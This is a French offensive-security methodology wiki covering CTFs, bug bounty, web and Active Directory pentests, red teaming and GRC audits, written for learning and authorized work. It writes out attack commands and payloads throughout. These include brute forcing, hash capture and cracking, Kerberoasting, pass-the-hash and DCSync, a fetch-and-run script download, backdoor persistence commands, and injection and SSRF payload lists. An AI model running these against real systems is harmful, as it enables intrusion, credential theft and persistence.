# Plan d'Attaque par Contexte / Wiki de Méthodologie

> Mes notes méthodologiques sur la façon d'aborder différents contextes de mission cybersécurité.

---

## Table des matières

1. [Comprendre la big picture / les 5 phases universelles](#1-comprendre-la-big-picture--les-5-phases-universelles)
2. [Contexte / CTF (Capture The Flag)](#2-contexte--ctf-capture-the-flag)
3. [Contexte / Bug Bounty](#3-contexte--bug-bounty)
4. [Contexte / Pentest Web (audit externe autorisé)](#4-contexte--pentest-web-audit-externe-autorisé)
5. [Contexte / Pentest Réseau Interne (Active Directory)](#5-contexte--pentest-réseau-interne-active-directory)
6. [Contexte / Red Team](#6-contexte--red-team)
7. [Contexte / Audit GRC (Governance, Risk, Compliance)](#7-contexte--audit-grc-governance-risk-compliance)
8. [Cheat sheet / Réflexes par symptôme](#8-cheat-sheet--réflexes-par-symptôme)
9. [Erreurs courantes à éviter](#9-erreurs-courantes-à-éviter)

---

## 1. Comprendre la big picture / les 5 phases universelles

Peu importe le contexte (CTF, bug bounty, pentest, red team), toute mission offensive suit le même squelette à 5 phases. Ce qui change c'est l'intensité, le périmètre, les contraintes légales, et les livrables.

```
1. Reconnaissance     → Cartographier la cible
2. Énumération        → Identifier les surfaces d'attaque exploitables
3. Exploitation       → Compromettre la cible
4. Post-exploitation  → Pivoter, escalader, persister
5. Reporting          → Documenter ce qui a été fait
```

**Pourquoi cette structure ?** Parce que chaque phase nourrit la suivante. Une mauvaise reco mène à manquer des opportunités d'attaque. Une mauvaise énumération mène à attaquer une mauvaise cible. Une mauvaise post-exploitation = un accès gagné, mais aucun impact démontrable.

**Règle d'or** : Plus je passe de temps en phases 1 et 2, moins je perds de temps en phase 3.

---

## 2. Contexte / CTF (Capture The Flag)

### Big picture

Un CTF est une compétition contrôlée. La cible est volontairement vulnérable, l'objectif est de récupérer un flag (chaîne au format `FLAG{...}`). Le but : apprendre, pas générer un impact commercial.

**Caractéristiques** :
- Cadre légal totalement permissif (tout est autorisé sur les machines du CTF)
- Pas de risque de "casser" la cible
- Temps limité (compétition)
- Solution unique attendue

### Méthodologie type / Machine CTF (HackTheBox, TryHackMe)

#### Étape 1 / Scan rapide des ports

**Ce que je fais** :
```bash
nmap -sV -sC -p- -T4 <IP>
```

**Pourquoi** :
- `-sV` / Identifier les versions des services (anciennes versions = vulnérabilités connues)
- `-sC` / Lancer les scripts NSE par défaut (énumération automatique)
- `-p-` / Scanner tous les 65535 ports (un service caché sur le port 8765 peut être la clé)
- `-T4` / Vitesse rapide (autorisée en CTF, à éviter sur des cibles réelles fragiles)

**Sortie attendue** : Une liste de ports ouverts avec leurs services. Chaque port ouvert est une porte d'entrée potentielle.

#### Étape 2 / Énumération approfondie de chaque service

Selon les ports trouvés, j'enchaîne :

**Si port 80/443 (Web)** :
```bash
# Brute force de répertoires
ffuf -u http://<IP>/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403

# Énumération de sous-domaines si vhosting
ffuf -u http://<IP>/ -H "Host: FUZZ.target.htb" -w /usr/share/wordlists/subdomains.txt -fs <size_to_filter>

# Identification de technologie
whatweb http://<IP>
```

**Pourquoi** : Les répertoires cachés (`/admin`, `/backup`, `/.git`) contiennent souvent les vulnérabilités.

**Si port 22 (SSH)** :
```bash
# Identifier la version OpenSSH
nmap -sV -p 22 <IP>

# Brute force si credentials par défaut suspectés
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<IP> -t 4
```

**Pourquoi** : En CTF, les credentials par défaut (`root:root`, `admin:password`) sont fréquents.

**Si port 445 (SMB)** :
```bash
# Énumération des partages
smbclient -L //<IP> -N
enum4linux -a <IP>
crackmapexec smb <IP>
```

**Pourquoi** : Des partages SMB non protégés contiennent souvent des fichiers de config, des notes, des sauvegardes utilisables.

**Si port 21 (FTP)** :
```bash
# Tentative anonymous
ftp <IP>
→ login: anonymous
→ password: anonymous
```

**Pourquoi** : Anonymous FTP activé = fichiers exposés. Toujours tester en premier.

#### Étape 3 / Exploitation et user shell

**Réflexe** : Une fois la vulnérabilité identifiée, je cherche une exploit publique avant de réinventer la roue.

```bash
# Recherche d'exploits
searchsploit <produit> <version>
searchsploit Apache 2.4.49

# Github recherche
# "CVE-XXXX-YYYY exploit github"
```

**Pourquoi** : 90% des CTF s'appuient sur des CVE connues avec des exploits déjà écrits.

#### Étape 4 / Privilege Escalation (PrivEsc)

Une fois sur la machine en tant qu'utilisateur normal, escalader vers root.

**Linux** :
```bash
# Téléchargement et exécution de LinPEAS
wget http://my-server/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh

# Vérifier sudo sans mot de passe
sudo -l

# Chercher les SUID
find / -perm -u=s -type f 2>/dev/null

# Cron jobs
cat /etc/crontab
```

**Windows** :
```bash
# WinPEAS
.\winPEAS.exe

# Vérifier les privilèges
whoami /priv

# Services mal configurés
sc query
```

**Pourquoi** : Le user flag est généralement dans `/home/user/user.txt`, le root flag dans `/root/root.txt`. Sans escalation, je n'ai que le user flag.

#### Étape 5 / Capture des flags

```bash
cat /home/<user>/user.txt
cat /root/root.txt
```

### Mindset CTF

- **Patience > Vitesse** / Une machine HTB peut prendre 4-8h en moyenne
- **Reconnaissance approfondie** / 60% du temps en reco/énum, 40% en exploit
- **Notes structurées** / Toujours documenter pendant la machine, pas après
- **Rabbit holes** / Si une piste mène à rien après 30 min, changer
- **Writeups** / Lire ceux des autres après avoir terminé = apprentissage massif

---

## 3. Contexte / Bug Bounty

### Big picture

Le bug bounty consiste à chasser des vulnérabilités sur des programmes publics (HackerOne, Bugcrowd, Intigriti, YesWeHack). Récompense financière par vulnérabilité validée.

**Caractéristiques** :
- Cadre légal strict (scope explicite, comportements interdits listés)
- Compétition mondiale (milliers de chasseurs sur la même cible)
- Pas de garantie de revenu (la majorité ne trouve rien)
- Focus sur les vulnérabilités à impact business

### Méthodologie type

#### Étape 1 / Sélection du programme

**Ce que je fais** : Lire **intégralement** le scope avant toute action.

```
Scope IN  : *.target.com, target.app
Scope OUT : blog.target.com, third-party services
Hors limites : DDoS, social engineering, scans automatisés non rate-limités
Vulnérabilités acceptées : SQLi, XSS, RCE, IDOR, SSRF, Auth bypass
Vulnérabilités exclues  : XSS self, missing security headers, CSRF logout
```

**Pourquoi** : Reporter une vulnérabilité hors scope = duplicata immédiat, perte de temps. Reporter une vulnérabilité dans la liste des exclusions = rapport rejeté.

#### Étape 2 / Reconnaissance approfondie

C'est ici que se gagnent les bounties. La plupart des chasseurs débutants attaquent le domaine principal. Les pros explorent les sous-domaines oubliés.

**Énumération de sous-domaines** :
```bash
# Subfinder
subfinder -d target.com -all -o subdomains.txt

# Amass (plus exhaustif, plus lent)
amass enum -d target.com -o amass_results.txt

# crt.sh (certificate transparency logs)
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u

# Combine
cat subdomains.txt amass_results.txt | sort -u > all_subdomains.txt
```

**Pourquoi** : Les sous-domaines oubliés (`dev.target.com`, `old-api.target.com`, `staging.target.com`) sont moins protégés que la prod principale.

**Identification des hosts vivants** :
```bash
httpx -l all_subdomains.txt -title -status-code -tech-detect -o live_hosts.txt
```

**Pourquoi** : Un sous-domaine en DNS n'est pas forcément accessible. `httpx` filtre les hosts vivants et donne des métadonnées (titre, code, techno).

**Découverte d'endpoints / Wayback Machine** :
```bash
# URLs historiques
gau target.com > urls.txt
waybackurls target.com >> urls.txt
sort -u urls.txt -o urls.txt

# Paramètres intéressants
cat urls.txt | grep -E "=|\?" | head -50
```

**Pourquoi** : Wayback Machine garde l'historique des sites. Des endpoints supprimés mais toujours fonctionnels peuvent contenir des vulnérabilités.

#### Étape 3 / Sélection de cibles à fort impact

**Priorités en bug bounty** :

```
1. RCE (Remote Code Execution)        → 10 000$ - 50 000$
2. SQLi authentifiée                   → 5 000$ - 20 000$
3. SSRF avec accès interne             → 5 000$ - 15 000$
4. Auth bypass / Privilege escalation  → 3 000$ - 10 000$
5. IDOR sur données sensibles          → 1 000$ - 5 000$
6. Stored XSS sur compte admin         → 500$ - 5 000$
```

**Ce que j'évite** :
- Self XSS (impact nul)
- CSRF sur actions non sensibles
- Missing security headers sans exploitation
- Information disclosure non sensible

#### Étape 4 / Exploitation et preuve de concept

**La preuve de concept (PoC) est obligatoire**. Sans elle, le rapport est rejeté.

Pour chaque vulnérabilité trouvée :

```
1. Captures d'écran de chaque étape
2. Requêtes HTTP brutes (Burp → "Copy as cURL")
3. Vidéo de l'exploitation si complexe
4. Impact démontré (pas juste "alert(1)" pour XSS)
5. Recommandation de remédiation
```

**Exemple PoC IDOR** :
```http
# Request 1 (mon compte, ID 1042)
GET /api/users/1042/invoices HTTP/1.1
Authorization: Bearer mon_token

# Response
{"invoices": [...mes factures...]}

# Request 2 (compte d'un autre, ID 1041)
GET /api/users/1041/invoices HTTP/1.1
Authorization: Bearer mon_token

# Response
{"invoices": [...factures d'un autre utilisateur...]}

→ Impact : accès non autorisé à toutes les factures de tous les utilisateurs
```

#### Étape 5 / Rapport professionnel

Structure attendue :

```
1. Titre clair : "IDOR allows reading any user's invoices"
2. Sévérité (CVSS Score) : 7.5 (High)
3. Description : 2-3 phrases
4. Étapes de reproduction : numérotées
5. Impact business : ce que ça coûte à l'entreprise
6. Remédiation : code corrigé suggéré
```

### Mindset bug bounty

- **Automatisation massive** / Outils personnalisés, scripts shell, monitoring continu
- **Patience extrême** / Des semaines/mois pour trouver une vraie vulnérabilité
- **Niche/spécialisation** / Choisir un angle (mobile, OAuth, SSRF, etc.) et l'approfondir
- **Communauté** / Twitter, Discord HackerOne, écouter les pros
- **Pas de plagiat** / Reporter une CVE déjà publique = duplicata

---

## 4. Contexte / Pentest Web (audit externe autorisé)

### Big picture

Mission commandée par un client pour auditer la sécurité d'une application web. Scope défini contractuellement, livrable = rapport détaillé.

**Caractéristiques** :
- Contrat signé (PASSI ou équivalent)
- Scope explicite (URLs, méthodes autorisées)
- Fenêtre d'intervention (horaires, dates)
- Approche méthodique (OWASP Testing Guide)
- Rapport professionnel attendu

### Méthodologie type / OWASP Testing Guide

#### Phase 1 / Information Gathering

**OWASP TG section 1**

```bash
# Identification des technologies
whatweb https://target.com
wappalyzer https://target.com

# Headers de réponse
curl -I https://target.com

# robots.txt et sitemap
curl https://target.com/robots.txt
curl https://target.com/sitemap.xml

# Discovery DNS
dig target.com ANY
dig axfr @ns.target.com target.com  # Zone transfer attempt

# Recherche dans les moteurs (Google Dorking)
# site:target.com filetype:pdf
# site:target.com inurl:admin
# site:target.com "internal use only"
```

**Pourquoi** : Avant d'attaquer, je dois savoir contre quoi je me bats (framework, langage, version, infrastructure).

#### Phase 2 / Configuration and Deployment

**OWASP TG section 2**

```bash
# Méthodes HTTP autorisées
curl -X OPTIONS https://target.com -i

# Headers de sécurité manquants
nikto -h https://target.com

# SSL/TLS audit
testssl.sh https://target.com
```

**Vérifications classiques** :
- HTTP Strict Transport Security (HSTS) présent ?
- Content Security Policy (CSP) défini ?
- X-Frame-Options présent (clickjacking) ?
- TLS 1.2+ uniquement ? Suites obsolètes désactivées ?
- Cookies avec flags `HttpOnly`, `Secure`, `SameSite` ?

#### Phase 3 / Identity Management

**OWASP TG section 3**

Tests sur le système d'authentification :

```http
# Énumération d'utilisateurs (réponses différentes selon existence)
POST /login → "Utilisateur inconnu"
POST /login → "Mot de passe incorrect"
→ Permet de deviner quels comptes existent

# Politique de mot de passe
POST /register → tester "a", "1", "password" → quelle longueur min ?

# Brute force protection
Tester 10 logins échoués → est-ce rate limited ?

# Account lockout
Après 5 échecs → le compte est-il verrouillé ? Pendant combien de temps ?
```

#### Phase 4 / Authentication Testing

```bash
# Burp Intruder sur le formulaire de login
# Avec une wordlist + grep sur "Invalid credentials"

# Default credentials
hydra -l admin -P /usr/share/wordlists/seclists/Passwords/default-passwords.txt https-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# Cookies de session
# Test prédictibilité (entropy)
# Test expiration côté serveur après logout
# Test cookie HttpOnly + Secure
```

#### Phase 5 / Authorization Testing

```bash
# Horizontal privilege escalation (IDOR)
GET /api/users/1042 → mes données
GET /api/users/1041 → données d'un autre ? (devrait être 403)

# Vertical privilege escalation
GET /admin → en tant qu'utilisateur normal (devrait être 403)

# Path traversal
GET /download?file=rapport.pdf
GET /download?file=../../../../etc/passwd
```

#### Phase 6 / Session Management

```bash
# Cookie HttpOnly check
document.cookie  // dans la console → cookie sensible accessible ?

# Session fixation
Login avec cookie X → après login, le cookie change-t-il ?

# CSRF tokens
POST /change-password → présence d'un token unique vérifié serveur ?
```

#### Phase 7 / Input Validation (le gros morceau)

Pour chaque champ d'entrée, tester systématiquement :

```
SQLi          → '  "  '--  ' OR 1=1--
XSS           → <script>alert(1)</script>  <img src=x onerror=alert(1)>
SSTI          → {{7*7}}  ${7*7}  <%= 7*7 %>
LDAPi         → *)(uid=*  *)(|(uid=*
XXE           → <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
SSRF          → http://127.0.0.1  http://169.254.169.254/
Command Inj   → ; ls  | ls  `ls`  $(ls)
Path Trav     → ../../../etc/passwd  ..%2F..%2F..%2Fetc%2Fpasswd
NoSQL Inj     → {"$ne": null}  {"$gt": ""}
```

**Pourquoi cette approche systématique** : En audit, on ne peut pas se permettre de manquer une vulnérabilité parce qu'on n'a pas pensé à tester. La checklist OWASP couvre tous les cas standards.

#### Phase 8 / Reporting

Le rapport est **le livrable**. Il doit être lisible par un dirigeant non technique ET par un développeur senior.

Structure type :

```
1. Executive Summary (1-2 pages, lisible par un C-level)
   - Contexte de la mission
   - Périmètre testé
   - Vulnérabilités majeures trouvées
   - Évaluation globale du risque
   - Recommandations stratégiques

2. Méthodologie (1 page)
   - Standards utilisés (OWASP, NIST, PASSI)
   - Outils utilisés
   - Limitations rencontrées

3. Résultats détaillés (le gros du rapport)
   Pour chaque vulnérabilité :
   - Titre
   - Sévérité (Critique/Haute/Moyenne/Faible)
   - CVSS Score
   - Description technique
   - Étapes de reproduction (captures d'écran)
   - Impact business
   - Recommandation de remédiation

4. Annexes
   - Liste complète des endpoints testés
   - Commandes/payloads utilisés
   - Glossaire technique
```

### Mindset pentest pro

- **Méthodique > Créatif** / Suivre OWASP, ne rien manquer
- **Documentation continue** / Chaque test consigné en temps réel
- **Communication client** / Reporting d'avancement, demandes de clarification
- **Respect du périmètre** / Ne JAMAIS sortir du scope contractuel
- **Légalité** / Comportement strictement défensif si tu accèdes à des données

---

## 5. Contexte / Pentest Réseau Interne (Active Directory)

### Big picture

Mission interne sur le réseau d'une entreprise. L'objectif : compromettre l'Active Directory en partant d'un poste utilisateur lambda. C'est le pentest le plus complet (et le plus complexe).

**Caractéristiques** :
- Accès physique ou VPN au réseau interne fourni
- Compte utilisateur de base souvent fourni
- Objectif final : Domain Admin (DA)
- Fenêtre courte (1-2 semaines max)
- Furtivité importante (éviter de déclencher les alertes du SOC)

### Méthodologie type

#### Étape 1 / Reconnaissance réseau

**Ce que je fais** :
```bash
# Découverte du réseau
nmap -sn 192.168.1.0/24    # ping sweep
nmap -sn 10.10.0.0/16      # plage plus large

# Identification des machines actives
# Avec ARP scan (plus rapide en LAN)
sudo arp-scan -l
```

**Pourquoi** : Connaître la topologie avant d'attaquer. Combien de machines ? Combien de serveurs ? Combien de postes utilisateurs ?

#### Étape 2 / Identification du Domain Controller

```bash
# Le DC héberge généralement les ports 53, 88, 389, 445, 636
nmap -p 53,88,389,445,636,3268 192.168.1.0/24 --open

# Confirmer en cherchant les services Kerberos
nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='target.local' <IP>
```

**Pourquoi** : Le DC est le cœur de l'AD. Tout pivote autour de lui. Identifier sa(es) IP en premier.

#### Étape 3 / Capture de credentials initiaux

Si je n'ai pas de compte fourni, je dois en obtenir un.

**Technique 1 / LLMNR/NBT-NS Poisoning avec Responder** :
```bash
# Écouter passivement les requêtes de résolution de noms
sudo responder -I eth0 -wrf

# Quand un utilisateur tente d'accéder à un partage inexistant
# (ex: \\inexistant\share), Responder répond "c'est moi"
# → capture du hash NTLMv2
```

**Pourquoi ça marche** : Sur un domaine AD typique, des milliers de requêtes LLMNR/NBT-NS sont émises chaque heure. Capturer un hash prend en général moins de 10 minutes.

**Technique 2 / Cracking du hash capturé** :
```bash
# Hashcat avec rockyou
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```

**Pourquoi** : Une fois le mot de passe en clair, j'ai un compte utilisateur légitime sur le domaine.

#### Étape 4 / Énumération AD avec un compte standard

Avec un compte de base (`user1:Password123`), je peux énumérer massivement l'AD.

**BloodHound (l'outil essentiel)** :
```bash
# Collecte des données
bloodhound-python -d target.local -u user1 -p Password123 -ns 192.168.1.10 -c all

# Import dans Neo4j
# Lancement de BloodHound GUI
```

**Pourquoi BloodHound** : Il cartographie graphiquement l'AD et trouve les "chemins" de compromission. Question typique : "Shortest path from user1 to Domain Admins" → BloodHound montre la chaîne d'exploitation à suivre.

**CrackMapExec (CME)** :
```bash
# Lister les partages SMB accessibles
cme smb 192.168.1.0/24 -u user1 -p Password123

# Énumération des utilisateurs du domaine
cme smb 192.168.1.10 -u user1 -p Password123 --users

# Énumération des groupes
cme smb 192.168.1.10 -u user1 -p Password123 --groups

# Tester quelles machines acceptent ces credentials
cme smb 192.168.1.0/24 -u user1 -p Password123
```

**Pourquoi** : CME me dit immédiatement quelles machines je peux accéder. Si user1 est admin local sur 10 machines, c'est 10 sources potentielles de credentials supplémentaires.

#### Étape 5 / Privilege Escalation et Lateral Movement

**Kerberoasting** :
```bash
# Demander les TGS de tous les comptes de service
GetUserSPNs.py target.local/user1:Password123 -dc-ip 192.168.1.10 -request

# Cracker les TGS hors ligne
hashcat -m 13100 tgs_hashes.txt rockyou.txt
```

**Pourquoi** : Les comptes de service AD ont souvent des mots de passe faibles et anciens. Kerberoasting les capture sans déclencher d'alerte.

**Pass-the-Hash** :
```bash
# Une fois un hash NT capturé (Mimikatz, dump SAM)
impacket-psexec target.local/administrateur@192.168.1.20 -hashes :aabbccddeeff112233445566
```

**Pourquoi** : Pas besoin de cracker le hash. NTLM permet de s'authentifier avec le hash directement.

**AS-REP Roasting** :
```bash
# Trouver les comptes sans pré-authentification Kerberos
GetNPUsers.py target.local/ -usersfile users.txt -dc-ip 192.168.1.10 -no-pass -format hashcat

# Cracker
hashcat -m 18200 asrep_hashes.txt rockyou.txt
```

**Pourquoi** : Certains comptes ont l'option "Do not require Kerberos preauthentication" activée. Ces comptes peuvent être attaqués sans aucun credential initial.

#### Étape 6 / Atteindre Domain Admin

Le chemin classique :

```
user1 (compte standard)
    ↓ via Kerberoasting / cracking
serviceaccount (admin local sur SRV-WEB-01)
    ↓ via Pass-the-Hash
admin_local sur SRV-WEB-01
    ↓ via Mimikatz (dump LSASS)
hash de DC$ machine account
    ↓ via DCSync attack
hash de tous les utilisateurs du domaine, y compris Administrator
    ↓ via Pass-the-Hash
Domain Admin
```

**DCSync (le coup de grâce)** :
```bash
secretsdump.py target.local/admin:password@192.168.1.10 -just-dc-user Administrator
```

**Pourquoi** : Avec les privilèges suffisants (Replicating Directory Changes), je peux demander au DC tous les hashes du domaine. Sans cracker, sans installer Mimikatz sur le DC.

### Mindset pentest interne

- **Furtivité** / Éviter les outils bruyants (msfconsole sur la cible)
- **Énumération massive** / 70% du temps en BloodHound + CME
- **Patience** / Une chaîne de 5-6 étapes peut prendre plusieurs jours
- **Documentation continue** / Chaque hash, chaque compte, chaque IP notés
- **Cleanup** / Supprimer ses artefacts après la mission (fichiers déposés, comptes créés)

---

## 6. Contexte / Red Team

### Big picture

La Red Team simule une vraie attaque ciblée d'un adversaire avancé (APT, criminel organisé). Différent du pentest classique : focus sur la furtivité, la persistance, et atteindre des objectifs business définis.

**Caractéristiques** :
- Engagement long (semaines/mois)
- Pas d'annonce au SOC (le SOC est testé)
- Objectifs précis ("voler les codes sources du produit X")
- Techniques avancées (custom malware, social engineering)
- Émulation d'un acteur de menace réel (TIBER-EU, ATT&CK)

### Méthodologie type / Kill Chain

#### Phase 1 / Reconnaissance OSINT

**Ce que je fais** :
- LinkedIn → identifier les employés clés
- Site web entreprise → infrastructure, partenaires
- GitHub → code source leaké, credentials
- Shodan/Censys → infrastructure exposée
- Wayback Machine → endpoints historiques
- Email harvesting (hunter.io, theHarvester)

**Pourquoi** : Construire une "carte d'attaque" complète sans toucher à la cible. Tout doit être fait passivement pendant cette phase.

```bash
# theHarvester pour les emails
theHarvester -d target.com -b google,linkedin,bing

# Shodan pour l'infrastructure exposée
shodan search "ssl:target.com"

# Recherche de credentials leakés
# breach-parse, dehashed, intelx
```

#### Phase 2 / Initial Access

Méthodes typiques :

**Spear Phishing (le plus fréquent)** :
```
1. Identifier une cible précise (employé RH, finance, IT)
2. Créer un email contextuel ("CV à pourvoir", "Facture impayée")
3. Joindre un document malveillant (Office macro, PDF exploit, LNK file)
4. Mettre en place une infrastructure C2 (Cobalt Strike, Sliver, Mythic)
5. Envoyer depuis un domaine typosquatté (targét.com)
```

**Drive-by Compromise** :
- Compromettre un site web fréquenté par les employés
- Watering hole attack

**Exploitation de service exposé** :
- VPN, Exchange, Citrix avec vulnérabilité publique

#### Phase 3 / Execution & Persistence

Une fois le foothold initial obtenu :

```bash
# Persistance Windows (Cobalt Strike example)
# Scheduled task
schtasks /create /sc onlogon /tn "WindowsUpdate" /tr "C:\Users\Public\backdoor.exe"

# Registry Run key
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v "Update" /t REG_SZ /d "C:\Users\Public\backdoor.exe"

# WMI Event Subscription
# Service installation
```

**Pourquoi** : Si je perds l'accès initial (l'employé éteint son PC), je dois pouvoir revenir.

#### Phase 4 / Defense Evasion

Critique en Red Team. Mes payloads doivent passer EDR, AV, et analyste SOC.

```
Techniques classiques :
- AMSI bypass
- ETW disable
- Process injection (Reflective DLL, ProcessHollowing)
- Living off the Land (LOLBAS) → utiliser les binaires Windows légitimes
- Token impersonation
- Direct syscalls (contourner les hooks EDR)
```

**Pourquoi** : Un payload Cobalt Strike par défaut est détecté en 30 secondes par les EDR modernes. Il faut customiser.

#### Phase 5 / Credential Access & Lateral Movement

Mêmes techniques que pentest interne (BloodHound, Kerberoasting, Pass-the-Hash) mais avec :
- Tempo plus lent (éviter les alertes)
- Outils customisés (pas de Mimikatz standard, détecté)
- Utilisation maximale du LOLBAS

#### Phase 6 / Exfiltration et atteinte de l'objectif

```
Objectif défini contractuellement : "voler le code source de Product X"

1. Identifier le serveur GitLab/Bitbucket interne
2. Compromettre un compte développeur via lateral movement
3. Clone du repository
4. Exfiltration via DNS tunneling, HTTPS chiffré, ou stockage cloud légitime (Google Drive)
5. Documentation de la chaîne complète
```

### Mindset Red Team

- **Penser comme un adversaire** / Quel est l'objectif business ? Comment un vrai attaquant procéderait ?
- **OpSec maximale** / Ne jamais utiliser ses propres credentials, infrastructure, IPs
- **Long-term planning** / 3-6 mois de mission, pas 1 semaine
- **Frustration vs efficacité** / Beaucoup d'échecs, peu de succès, mais succès = critiques
- **Reporting narratif** / Le rapport raconte une histoire d'attaque, pas une liste de CVE

---

## 7. Contexte / Audit GRC (Governance, Risk, Compliance)

### Big picture

L'audit GRC n'est pas de l'attaque technique. C'est l'évaluation de la conformité d'une organisation par rapport à un référentiel (ISO 27001, NIS 2, RGPD, PCI-DSS). C'est ma cible métier moyen-terme.

**Caractéristiques** :
- Approche documentaire et conversationnelle (entretiens, revue de politiques)
- Peu/pas de tests techniques
- Livrable : rapport d'écart par rapport à la norme
- Standards : ISO 27001, NIST CSF, NIS 2, RGPD, PCI-DSS, SOC 2

### Méthodologie type / Audit ISO 27001

#### Étape 1 / Pré-engagement

```
1. Définir le scope (quels systèmes, quels processus)
2. Identifier les parties prenantes (CISO, RSSI, DPO, équipes IT)
3. Récupérer la documentation existante :
   - PSSI (Politique de Sécurité du Système d'Information)
   - Registre des actifs
   - Analyse de risque existante
   - Plan de continuité d'activité
4. Préparer le planning d'entretiens
```

#### Étape 2 / Évaluation des 14 domaines ISO 27001:2022

**A.5 Politiques de sécurité de l'information**
```
Questions à poser :
- La PSSI est-elle formalisée et signée par la direction ?
- A-t-elle été révisée dans les 12 derniers mois ?
- Est-elle communiquée à tous les employés ?

Documents à demander :
- Le document PSSI
- Le compte-rendu de la dernière revue
- Les preuves de communication (newsletter, formations)
```

**A.6 Organisation de la sécurité**
```
- Existe-t-il un RSSI nommé ?
- Quelles sont les responsabilités définies (matrice RACI) ?
- Comment la séparation des tâches est-elle gérée ?
```

**A.8 Gestion des actifs**
```
- Existe-t-il un inventaire des actifs (matériels, logiciels, données) ?
- Cet inventaire est-il maintenu à jour (date de dernière MAJ) ?
- La classification des données est-elle définie (Public/Interne/Confidentiel/Restreint) ?
```

**A.9 Contrôle d'accès** (le plus testé)
```
- Politique de gestion des comptes (création, modification, suppression)
- Revue d'accès périodique (semestrielle ?)
- Politique de mot de passe (longueur, complexité, rotation)
- MFA déployé sur les comptes sensibles ?
- Gestion des comptes à privilèges (PAM en place ?)
```

**A.12 Sécurité des opérations**
```
- Procédure de gestion des changements
- Capacity planning
- Sauvegardes (fréquence, test de restauration)
- Journalisation et monitoring (SIEM en place ?)
- Gestion des vulnérabilités (patch management, scans réguliers)
```

**A.14 Sécurité du cycle de développement**
```
- SDLC sécurisé formalisé ?
- Tests de sécurité dans la CI/CD (SAST, DAST) ?
- Pentest avant mise en production ?
- Code review obligatoire ?
```

**A.16 Gestion des incidents**
```
- Procédure de réponse à incident formalisée
- Équipe CSIRT identifiée
- Tests de la procédure (table-top exercises) ?
- Communication crise (qui prévient les autorités, les clients) ?
```

#### Étape 3 / Tests techniques limités

L'auditeur GRC peut faire quelques vérifications techniques pour valider les déclarations :

```bash
# Vérifier que MFA est bien activé sur les comptes admin
# Vérifier que les sauvegardes existent et sont restaurables
# Vérifier que les logs sont centralisés
# Vérifier que le scan de vulnérabilités tourne
```

#### Étape 4 / Rapport d'audit GRC

Structure type :

```
1. Executive Summary
   - Score de maturité global (sur 5)
   - Niveau de conformité ISO 27001 (%)
   - Top 5 des écarts critiques

2. Méthodologie
   - Référentiel utilisé (ISO 27001:2022)
   - Périmètre audité
   - Personnes interviewées
   - Documents revus

3. Constats par domaine
   Pour chaque domaine ISO :
   - Niveau de conformité
   - Écarts constatés (preuve, citation, observation)
   - Risques associés
   - Recommandations
   - Priorité (Critique/Haute/Moyenne/Faible)

4. Plan d'action
   - Quick wins (< 1 mois)
   - Court terme (3-6 mois)
   - Long terme (> 6 mois)
   - Estimation budgétaire

5. Annexes
   - Liste des documents revus
   - Comptes-rendus d'entretiens
   - Matrice de conformité détaillée
```

### Mindset GRC

- **Documentation > Technique** / 80% du temps en revue documentaire et entretiens
- **Communication business** / Parler le langage du management
- **Approche risque** / Tout écart doit être contextualisé par son risque
- **Pragmatisme** / Une organisation n'est jamais 100% conforme, prioriser
- **Pédagogie** / Expliquer le pourquoi de chaque exigence, pas juste pointer du doigt

---

## 8. Cheat sheet / Réflexes par symptôme

```
SYMPTÔME                            → RÉFLEXE

Page web avec paramètre ?id=        → Tester SQLi (' AND 1=2)
Champ de recherche                  → Tester XSS (<script>alert(1)</script>)
Formulaire email/contact            → Tester SSTI ({{7*7}})
Champ qui inclut une URL            → Tester SSRF (http://127.0.0.1)
Endpoint avec ID numérique          → Tester IDOR (changer l'ID)
JWT dans Authorization              → Décoder, modifier role, alg:none
Cookie security/role/admin          → Tester modification côté client
Login form sans rate limiting       → Brute force (hydra/Burp Intruder)
Erreur 500 sur entrée modifiée      → Creuser, c'est cassé quelque part
Erreur 403 sur /admin               → Tester bypass (méthodes HTTP, headers)
Port 21 ouvert                      → Tester anonymous FTP
Port 22 ouvert                      → Identifier version OpenSSH, brute force
Port 445 ouvert                     → Énumération SMB (cme, smbclient)
Port 3306 ouvert                    → Tester credentials par défaut MySQL
Port 27017 ouvert                   → MongoDB souvent sans auth (mongo direct)
Port 3389 ouvert                    → Test BlueKeep, brute force RDP
TTL=128 dans une réponse            → Cible Windows probable
TTL=64 dans une réponse             → Cible Linux probable
Subdomain new/dev/staging           → Souvent moins protégé que prod
robots.txt présent                  → Lire, indices sur structure
.git accessible publiquement        → git-dumper, code source exposé
PHP version visible dans headers    → Chercher CVE pour cette version
```

---

## 9. Erreurs courantes à éviter

### En CTF
- Lancer 50 outils en parallèle sans analyser les sorties
- Ne pas lire les indices fournis (ils sont là pour une raison)
- Faire un nmap incomplet (`-T4` sans `-p-`)
- Ignorer les ports "non standard" (8000, 8080, 9000)
- Abandonner après 30 minutes sur une étape

### En Bug Bounty
- Reporter sans lire le scope → duplicata, perte de temps
- Reporter une CVE publique sans PoC original → rejet
- Spam de rapports de faible qualité → bannissement du programme
- Ne pas tester les sous-domaines secondaires → opportunités manquées
- Mauvais reporting (pas de captures, pas d'étapes claires)

### En Pentest professionnel
- Sortir du scope → faute professionnelle grave
- Casser une application en production → perte de réputation
- Ne pas notifier le client avant des tests intrusifs (DoS, exploitation)
- Lire ou exfiltrer des données sensibles (RGPD violation)
- Mauvaise documentation → rapport invendable

### En Red Team
- Utiliser des outils standards (Mimikatz, Cobalt Strike par défaut) → détection immédiate
- OpSec faible (mêmes IPs, mêmes domaines) → attribution facile
- Communications C2 en clair → SOC remonte la trace
- Persistance bruyante (Run keys, scheduled tasks visibles)
- Documentation trop technique pour le client final

### En GRC
- Approche "tick the box" sans comprendre les risques métier
- Ne pas adapter le langage au public (technique vs management)
- Recommandations irréalistes (budget, ressources)
- Manquer de pragmatisme (exiger la perfection sur tout)
- Confondre conformité et sécurité (être conforme ≠ être sécurisé)

---

## Ce qui reste vrai dans tous les contextes

**Méthodologie > Outillage** / Les outils changent, la méthodologie reste

